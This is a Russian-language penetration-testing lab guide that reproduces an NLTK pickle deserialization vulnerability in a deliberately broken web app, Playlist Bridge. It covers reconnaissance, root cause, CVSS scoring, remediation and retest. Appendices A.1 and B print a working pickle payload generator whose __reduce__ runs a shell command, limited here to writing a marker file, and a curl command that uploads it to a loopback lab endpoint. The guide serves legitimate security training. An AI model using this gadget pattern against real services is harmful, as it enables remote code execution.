# LAB-06 — Небезопасная десериализация NLTK (CWE-502 / CVE-2026-78683)

**Контрольный маршрут (ориентир для Whitebox после discovery):** `POST /_lab/cve/nltk-model/`. В Blackbox сначала обнаружить фактический upload workflow; путь не является начальной точкой разведки.
**Граница PoC:** используется фактический `TransitionParser.parse()` из NLTK; пустой список dependency graphs исключает inference и оставляет только уязвимую десериализацию модели

## 1. Цель

Проверить, достигает ли контролируемый модельный файл уязвимого вызова `TransitionParser.parse()` в NLTK 3.9.4. Метод загружает модель через `pickle_load()` с `restricted=False`. Для PoC передаётся пустой список dependency graphs: это заставляет метод выполнить десериализацию, но не запускает inference и не требует обученной модели. Маркерный файл создаётся в temp-каталоге процесса и удаляется обработчиком после проверки.

## 2. Подготовка

**Общая подготовка Kali, запуск уязвимого overlay, synthetic accounts и cookie sessions:** [KALI-QUICKSTART.md](KALI-QUICKSTART.md). Выполните разделы 1–4 перед аутентифицированными проверками; для анонимных LAB cookie jar не требуется.


Использовать vulnerable overlay, тестовую учётную запись, loopback-only адрес и отдельную лабораторную БД. В изолированном наборе зависимостей должны присутствовать NLTK 3.9.4 и его обязательные runtime-зависимости (`click`, `joblib`, `regex`, `tqdm`). В vulnerable Dockerfile они перечисляются явно, поскольку установка выполняется с `--no-deps`; отсутствие этих библиотек может прервать импорт NLTK до вызова уязвимого метода. Проверить отсутствие публичного ingress. Записать commit SHA и фактический image ID.

## 3. Blackbox — разведка импорта моделей из Kali

### 3.1 Обнаружение загрузочного workflow

Откройте приложение в обычном браузере Kali и просмотрите DevTools → Network; Burp Proxy — необязательная альтернатива. Пройдите доступные функции библиотеки, импорта и загрузки. Найдите фактические import/upload запросы и запишите URL, метод, имя multipart field, расширение, MIME, размер, роль и ответ. Отдельно установите, принимает ли найденный штатный workflow именно NLTK-модель: обычная загрузка аудио или другого файла не доказывает наличие NLTK sink. Если upload UI не найден, проверьте HTML/JS, OpenAPI и ограниченный ffuf discovery на локальном http://127.0.0.1:8001. Не начинайте с заранее подставленного URL.

Команды для этого этапа (Kali, только локальный стенд):

```bash
export LAB_BASE='http://127.0.0.1:8001'
curl -sS -i "$LAB_BASE/"
curl -sS "$LAB_BASE/" | grep -Eo '(href|src|action)="[^"]+"' | sort -u
curl -sS -i "$LAB_BASE/api/docs/"
curl -sS -i "$LAB_BASE/api/v1/openapi.json"
test -r /usr/share/seclists/Discovery/Web-Content/common.txt
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u "$LAB_BASE/FUZZ" -mc all -fc 404 -rate 5 -t 5
```

ffuf выдаёт только кандидатов. Подтвердите каждый путь curl -i и реальным workflow браузера. Не отправляйте pickle на штатные upload endpoints, пока отдельно не установлено, что endpoint предназначен для NLTK-моделей.

### 3.2 Baseline и проверка версии поведения

1. Загрузить маленький допустимый тестовый файл, затем маленький невалидный файл; сохранить status и сообщение ошибки.
2. Сравнить ограничения расширения, MIME, размера и содержимого. Не загружать модели из интернета или неизвестные pickle.
3. В Kali создайте локальный benign marker payload inline-командой Python из Приложения A.1; отдельный checkout проекта и перенос генератора на Kali не требуются.
4. Перед отправкой проверьте `__reduce__`: payload содержит только фиксированную команду `printf`, создающую marker-файл `/tmp/nltk-cve-78683-lab-proof.txt`. Обработчик читает и удаляет этот файл. Payload не читает другие файлы, секреты и не открывает сеть. После генерации выполните `sha256sum lab-model.pkl` и `file lab-model.pkl`.

### 3.3 Безопасное подтверждение CVE

Для подтверждения именно upstream CVE используйте отдельный изолированный маршрут LAB `POST /_lab/cve/nltk-model/`, указанный в начале руководства как контрольная точка Whitebox. Это специальный PoC endpoint, а не утверждение о том, что штатная загрузка Playlist Bridge обрабатывает NLTK-модели. В Blackbox сначала обнаружьте маршрут через доступную навигацию, HTML/JS, OpenAPI или ограниченный discovery; если маршрут не обнаружен, зафиксируйте это ограничение и не подменяйте его предположением. Затем отправьте benign payload командой `curl -F` из Приложения A; Burp Repeater — необязательная альтернатива. Положительное доказательство — ответ содержит `deserialization_path=TransitionParser.parse` и ожидаемый marker; это подтверждает достижение upstream vulnerable method на изолированном endpoint, но само по себе не доказывает уязвимость штатного бизнес-workflow. Сохранить обезличенные request/response, точную версию NLTK и SHA-256 payload. Не используйте сторонние pickle и не расширяйте PoC.

## 4. Blackbox-гипотеза

Если маркер появляется после вызова `TransitionParser.parse()` с загруженным файлом, подтверждено выполнение pickle gadget во время десериализации. Сам факт приёма файла или HTTP 200 не доказывает эксплуатацию.

## 5. Whitebox — первопричина

1. Проверить `requirements-vulnerable.txt`, обязательные runtime-зависимости NLTK и фактическую версию пакета в контейнере.
2. Проследить `/_lab/cve/nltk-model/` до `insecure_nltk_model_import`.
3. Подтвердить путь `insecure_nltk_model_import` → `TransitionParser.parse([], model_path)` → `pickle_load(f)` с параметром `restricted=False` по исходнику NLTK 3.9.4.
4. Сопоставить вызов с официальным advisory NLTK [GHSA-rhp5-r9x4-f5g2](https://github.com/nltk/nltk/security/advisories/GHSA-rhp5-r9x4-f5g2) / CVE-2026-78683.
5. Зафиксировать границу: LAB вызывает upstream `TransitionParser.parse()` напрямую из изолированного endpoint; пустой список dependency graphs исключает inference. Это подтверждает уязвимый метод библиотеки, но не означает, что штатные бизнес-функции Playlist Bridge используют NLTK.

Проверка версии зависимости выполняется на Docker-хосте только для Whitebox-инвентаризации; все HTTP-разведка и эксплуатационные запросы выполняются из Kali Linux:

```powershell
rg -n "nltk|TransitionParser|pickle_load|insecure_nltk_model_import" requirements*.txt Dockerfile* config transfer scripts
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import nltk; print('NLTK_VERSION=', nltk.__version__)"
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -m pip show nltk
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py test transfer.tests.test_broken_lab.BrokenLabCveTests
```

rg показывает места объявления зависимости и вызова sink; Python-команды выводят версию и metadata пакета; тестовый класс подтверждает уязвимое поведение ветки broken, а не исправление.

```text
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import nltk; print(nltk.__version__)"
```

## 6. Оценка риска

- **CWE-502:** Deserialization of Untrusted Data.
- **CVE-2026-78683:** affected NLTK `<=3.9.4`, fixed в `3.10.0`. Upstream CVSS 3.1: 9.6 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H`); CVSS 4.0: 9.4 (`CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H`). Это upstream оценки, а не автоматически app-level score. Официальный advisory: [GHSA-rhp5-r9x4-f5g2](https://github.com/nltk/nltk/security/advisories/GHSA-rhp5-r9x4-f5g2); уязвимый upstream source: [NLTK 3.9.4 `transitionparser.py`](https://github.com/nltk/nltk/blob/3.9.4/nltk/parse/transitionparser.py).
- Подтверждено только поведение конкретного sink и маркерного артефакта.
- Условия: endpoint достижим, файл контролируется атакующим, уязвимая реализация присутствует.
- Не утверждать, что штатная бизнес-функция Playlist Bridge использует NLTK, если это не доказано.

## 7. Рекомендации по устранению уязвимости и ретест

Для устранения CVE-2026-78683 минимальная исправленная версия — NLTK `3.10.0`; однако для актуального защищённого развёртывания не следует останавливаться на `3.10.0`: использовать поддерживаемую версию не ниже `3.10.3` с учётом последующих исправлений небезопасной pickle-десериализации и проверять актуальные advisories перед фиксацией версии. По возможности полностью исключить загрузку pickle из недоверенных источников, контролировать происхождение и целостность моделей, ограничить права процесса и вынести обработку моделей в изолированный worker. Пересобрать образ, проверить фактическую версию и повторить тот же payload: запрещённый global должен отклоняться до создания marker-файла. Отдельно проверить легитимный импорт доверенной модели.

## 8. Материалы для отчётной документации

Приложить HTTP multipart request/response, SHA-256 артефакта, исходник генератора, фактическую версию NLTK, фрагмент call chain, advisory и вывод теста.

> Blackbox-этап показал [фактический ответ]. Whitebox-анализ подтвердил путь `TransitionParser.parse()` → `pickle_load()` в NLTK [версия]. Маркерный файл [SHA-256] вызвал [результат]. Тест подтверждает upstream vulnerable method на изолированном endpoint; использование NLTK в иных бизнес-функциях оценивается отдельно.

## полный паспорт тест-кейса

| Поле | Заполняемые сведения |
|---|---|
| ID / название | LAB-06 — Небезопасная десериализация NLTK |
| Объект / версия | Playlist Bridge, broken; NLTK [фактическая версия]; commit [SHA] |
| Методика | Blackbox → Whitebox → dependency fix → retest |
| Точка входа / метод | POST /_lab/cve/nltk-model/; multipart model |
| CWE / CVE | CWE-502 / CVE-2026-78683 |
| OWASP WSTG | OWASP WSTG latest (рабочая редакция 2026): WSTG-INJT-20 — Insecure Deserialization; при оформлении результата зафиксировать дату и редакцию каталога, поскольку latest может изменяться. |
| MITRE ATT&CK | Не назначается автоматически: локальный PoC и CWE/CVE сами по себе не доказывают конкретную технику ATT&CK; указывать технику только при совпадении с фактически наблюдавшимся поведением. |
| CVSS | Upstream CVSS 3.1: 9.6 и CVSS 4.0: 9.4; app-level score пересчитать с учётом обязательной аутентификации endpoint и фактического пути загрузки |
| Актив / CIA | Процесс web-контейнера, модельный артефакт и доступные процессу ресурсы |
| Предусловия / роль | [аутентификация, доступ к upload endpoint, лимит файла, версия NLTK] |
| Инструменты и версии | [Burp/curl/Python/Docker, генератор payload, версии] |
| Разведка | [upload surface, формат, ограничения, baseline легитимной модели] |
| Гипотеза | [загруженный файл достигает `TransitionParser.parse()` и вызывает небезопасную десериализацию] |
| Шаги | [генерация marker pickle, multipart upload, вызов `TransitionParser.parse()` с пустым dependency-graph list, фиксация ответа] |
| Контрольный сценарий | [легитимный доверенный артефакт или безопасный отказ] |
| Ожидаемый результат | [маркерный результат на зафиксированной уязвимой версии] |
| Фактический результат | [версия, HTTP status, proof; без дополнительных payload effects] |
| Доказательства | [payload SHA-256, request/response, pip show, timestamp] |
| Статус | [CVE method reproduced / not reproduced / patched version blocks marker] |
| Whitebox-причина | [endpoint → `TransitionParser.parse()` → `pickle_load(f, restricted=False)`] |
| Влияние CIA | [выполнение в контексте процесса при достижимости sink] |
| Границы | [изолированный endpoint подтверждает upstream method; пустой graph list исключает inference; не утверждать использование NLTK другими бизнес-функциями без отдельного call-path evidence] |
| Риск | [версия advisory и применимость к приложению] |
| Исправление | Обновить до исправленной версии и исключить десериализацию недоверенных моделей |
| Retest | [тот же benign marker не исполняется; легитимный workflow работает] |
| Регрессия | [импорт доверенных данных и штатные функции] |
| Итог | [приложение уязвимо / демонстрация библиотеки / не подтверждено] |

**Шаблон описания результата:** «В LAB-06 проверена обработка модельного файла библиотекой NLTK [версия]. Blackbox-запрос привёл к [результат]. Whitebox-анализ показал достижение [sink] и сопоставление версии с CVE-2026-78683. При этом [указать, доказана ли связь с бизнес-функцией приложения]. После обновления до [версия] повторный benign marker test дал [результат]».

**Приложения:** E-01 upload request/response; E-02 генератор и SHA-256 артефакта; E-03 версия зависимости; E-04 upstream advisory/call chain; E-05 diff и retest. Не публиковать payload, содержащий реальные команды/данные; использовать только безопасный маркер.

## Приложение A. Разбор команд NLTK PoC

curl -sS -i показывает HTTP headers/body. Найдите реальную upload-функцию через интерфейс и DevTools Network и зафиксируйте multipart field name. Benign payload генерируется непосредственно в Kali Python heredoc-командой из раздела A.1, поэтому перенос файла с Windows или отдельный checkout на Kali не требуется. В `__reduce__` должен находиться только фиксированный `printf` marker; не добавляйте чтение файлов, секретов, сетевые вызовы или другие команды. В curl -b передаётся тестовая сессия; -F создаёт multipart/form-data; @ указывает локальный файл; filename задаёт имя в multipart; type задаёт заявленный MIME. Успех ограничен маркером и подтверждением TransitionParser.parse. Это не доказывает, что обычная бизнес-логика приложения загружает пользовательские модели, и не разрешает произвольные pickle-файлы.


### A.1 Генерация benign payload в Kali и отправка

```bash
python3 - <<'PY'
import pickle
import subprocess

class MarkerPayload:
    def __reduce__(self):
        command = "printf NLTK-CVE-78683-OK > /tmp/nltk-cve-78683-lab-proof.txt"
        return subprocess.check_output, (["/bin/sh", "-c", command],)

with open("lab-model.pkl", "wb") as payload_file:
    payload_file.write(pickle.dumps(MarkerPayload()))
print("Created lab-model.pkl")
PY
sha256sum lab-model.pkl
file lab-model.pkl
curl -sS -i -b reader.cookies -F 'model=@lab-model.pkl;filename=lab-model.pkl;type=application/octet-stream' http://127.0.0.1:8001/_lab/cve/nltk-model/
```

Python heredoc запускается непосредственно в Kali и создаёт `lab-model.pkl` в текущем каталоге, поэтому отдельный checkout/копирование файла с Windows не требуется. `pickle.dumps` сериализует объект; `__reduce__` задаёт единственное фиксированное действие на целевой стороне — `printf` записывает маркер в `/tmp`, который обработчик читает и удаляет. В curl `-b` передаёт тестовую сессию; `-F` создаёт multipart/form-data; `model=` — точное имя поля обработчика; `@` прикладывает локальный файл; `filename` задаёт имя в multipart; `type` задаёт заявленный MIME. Ожидайте marker и подтверждение `TransitionParser.parse()`. Это доказательство относится к намеренно уязвимому обработчику и не означает, что пользовательские модели загружаются таким образом в обычной бизнес-логике. После теста удалите локальный payload командой `rm -f lab-model.pkl`. Не отправляйте случайный файл и не заменяйте фиксированную команду payload на чтение файлов, секретов или сетевые действия.

### A.2 Negative control, версия зависимости, retest и очистка

Проверьте, что некорректный обычный файл не создаёт marker и отклоняется обработчиком. Затем выполните контрольную загрузку из Kali:

```bash
printf 'not-a-pickle' > invalid-model.bin
curl -sS -i -b reader.cookies -F 'model=@invalid-model.bin;filename=invalid-model.bin;type=application/octet-stream' http://127.0.0.1:8001/_lab/cve/nltk-model/
rm -f invalid-model.bin lab-model.pkl
```

Ожидается HTTP 400 и JSON с ошибкой типа исключения; отсутствие marker обязательно, но не является самостоятельным доказательством исправления. Удалите локальные файлы только после сохранения их SHA-256 и обезличенных ответов.

Команды ниже выполняются в PowerShell на Windows-хосте:

```powershell
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import nltk; print('NLTK=', nltk.__version__)"
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -m pip show nltk
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py test transfer.tests.test_broken_lab.BrokenLabCveTests
```

Первая команда показывает реально импортируемую версию NLTK; вторая — metadata пакета и место установки; третья запускает regression tests лабораторного vulnerable path. Для исправленного checkout сначала остановите предыдущий Compose project, пересоберите web без cache и поднимите тот же изолированный overlay, чтобы test-only маршрут оставался доступен:

```powershell
docker compose -f compose.yaml -f compose.vulnerable.yaml down
docker compose -f compose.yaml -f compose.vulnerable.yaml build --no-cache web
docker compose -f compose.yaml -f compose.vulnerable.yaml up -d
docker compose -f compose.yaml -f compose.vulnerable.yaml ps
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import nltk; print('NLTK_VERSION=', nltk.__version__)"
```

Затем повторите тот же benign payload A.1: исправленная версия должна отклонить pickle до появления marker. Не выполняйте этот retest на broken: ветка сохраняет уязвимый метод для воспроизведения. В отчёте отдельно укажите, что подтверждён upstream sink на isolated endpoint, а не использование NLTK штатным workflow приложения.


**Уточнение о regression tests:** BrokenLabCveTests предназначен для воспроизведения уязвимой версии NLTK 3.9.4 и Requests 2.30.0 в ветке broken. Он не является тестом исправления и не должен запускаться как pass-критерий на patched checkout. На исправленном deployment повторите тот же payload A.1, проверьте фактическую версию NLTK и отсутствие marker. Добавьте отдельный patched regression test, который подтверждает безопасный отказ без исполнения pickle gadget; не копируйте vulnerable assertion о появлении marker.


## Приложение B. CLI-разведка загрузчика и границы безопасного pickle PoC

```bash
export LAB_HOST='127.0.0.1'
export LAB_BASE="http://$LAB_HOST:8001"
nmap -n -Pn -sT -sV -p 8001 "$LAB_HOST"
whatweb -a 1 "$LAB_BASE/"
curl -sS "$LAB_BASE/" -o lab06-index.html
grep -Ein '<form|type=.file|enctype=.multipart/form-data|model|upload' lab06-index.html
python3 - <<'PY'
import pickle, subprocess
class Marker:
    def __reduce__(self):
        return subprocess.check_output, (["/bin/sh", "-c", "printf NLTK-CVE-78683-OK > /tmp/nltk-cve-78683-lab-proof.txt"],)
with open("lab06-benign-model.pkl", "wb") as stream:
    pickle.dump(Marker(), stream)
PY
sha256sum lab06-benign-model.pkl
file lab06-benign-model.pkl
curl -sS -i -b reader.cookies \
  -F 'model=@lab06-benign-model.pkl;filename=lab06-benign-model.pkl;type=application/octet-stream' \
  "$LAB_BASE/_lab/cve/nltk-model/"
rm -f lab06-benign-model.pkl
```

Nmap/WhatWeb определяют сервис; `grep` ищет публичные upload forms. Если обычный пользовательский workflow не загружает NLTK-модели, зафиксируйте это как ограничение Blackbox: специальный endpoint подтверждает upstream-компонент, а не достижимость через штатную бизнес-функцию. Python создаёт только учебный pickle с фиксированным marker; `sha256sum` фиксирует хэш, `file` определяет формат, `curl -F` отправляет multipart-поле `model`. Успех — ответ с `deserialization_path=TransitionParser.parse` и ожидаемым proof.

Не используйте чужие pickle, чтение файлов, секретов или сетевые вызовы. Удалите локальный payload после запроса; серверная fixture удаляет marker в блоке очистки. Retest: на исправленной версии NLTK marker не создаётся, небезопасный путь десериализации недостижим; отдельно подтвердите штатную загрузку допустимых данных.
